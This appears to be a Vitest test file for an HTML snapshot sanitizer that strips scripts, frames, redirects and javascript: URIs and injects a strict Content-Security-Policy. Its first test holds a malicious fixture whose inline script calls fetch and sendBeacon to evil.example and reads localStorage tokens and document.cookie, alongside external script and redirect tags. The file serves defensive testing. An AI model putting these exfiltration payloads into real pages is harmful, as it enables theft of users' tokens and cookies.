import { describe, expect, it } from 'vitest';
import { sanitizeSnapshotHtml } from '../sanitizeSnapshot';

const EXPECTED_CSP_META =
  '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; style-src \'unsafe-inline\'; script-src \'unsafe-inline\'; img-src data:;">';

describe('sanitizeSnapshotHtml', () => {
  it('strips dangerous tags, external scripts/styles, javascript: URIs, and exfiltration APIs while injecting strict CSP', () => {
    const malicious = `<!DOCTYPE html>
<html>
  <head>
    <meta http-equiv="Content-Security-Policy" content="default-src *">
    <meta http-equiv="refresh" content="0;url=https://evil.example">
    <base href="https://evil.example/">
    <link rel="stylesheet" href="https://evil.example/steal.css">
    <script src="https://evil.example/evil.js"></script>
    <script src="https://evil.example/selfclose.js" />
    <style>.card { color: #1F2430; }</style>
  </head>
  <body>
    <iframe src="https://evil.example/frame"></iframe>
    <object data="https://evil.example/obj"></object>
    <embed src="https://evil.example/emb">
    <a href="javascript:alert(1)">Click</a>
    <a href="j a v a s c r i p t:alert(2)">Obfuscated</a>
    <script>
      fetch('https://evil.example/leak');
      const xhr = new XMLHttpRequest();
      navigator.sendBeacon('https://evil.example/b', 'x');
      const ls = localStorage.getItem('token');
      const ck = document.cookie;
      const topWin = window.top;
      const parentWin = window.parent;
    </script>
  </body>
</html>`;

    const out = sanitizeSnapshotHtml(malicious);

    expect(out).toContain(EXPECTED_CSP_META);
    expect(out).not.toMatch(/default-src \*/i);
    expect(out).not.toMatch(/http-equiv\s*=\s*["']?refresh/i);
    expect(out).not.toMatch(/<base\b/i);
    expect(out).not.toMatch(/<link\b/i);
    expect(out).not.toMatch(/<script\b[^>]*\bsrc\s*=/i);
    expect(out).not.toMatch(/<iframe\b/i);
    expect(out).not.toMatch(/<object\b/i);
    expect(out).not.toMatch(/<embed\b/i);
    expect(out).not.toMatch(/j\s*a\s*v\s*a\s*s\s*c\s*r\s*i\s*p\s*t\s*:/i);
    expect(out).not.toMatch(/\bfetch\s*\(/i);
    expect(out).not.toContain('XMLHttpRequest');
    expect(out).not.toContain('sendBeacon');
    expect(out).not.toContain('localStorage');
    expect(out).not.toMatch(/document\s*\.\s*cookie/i);
    expect(out).not.toMatch(/window\s*\.\s*top/i);
    expect(out).not.toMatch(/window\s*\.\s*parent/i);
  });

  it('preserves safe inline HTML, CSS, data-URI images, and micro-animation JS, and prepends CSP when <head> is absent', () => {
    const safeFragment = `
<style>
  .poster { background: #FAF6EE; border: 2px solid #1F2430; }
</style>
<div class="poster">
  <h1 id="title">Flamingo Diner</h1>
  <img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="doodle" />
</div>
<script>
  const el = document.getElementById('title');
  if (el) el.dataset.ready = 'true';
</script>`;

    const out = sanitizeSnapshotHtml(safeFragment);

    expect(out.startsWith(EXPECTED_CSP_META)).toBe(true);
    expect(out).toContain('.poster { background: #FAF6EE; border: 2px solid #1F2430; }');
    expect(out).toContain('<h1 id="title">Flamingo Diner</h1>');
    expect(out).toContain('data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=');
    expect(out).toContain("document.getElementById('title')");
    expect(out).toContain("el.dataset.ready = 'true'");
  });
});
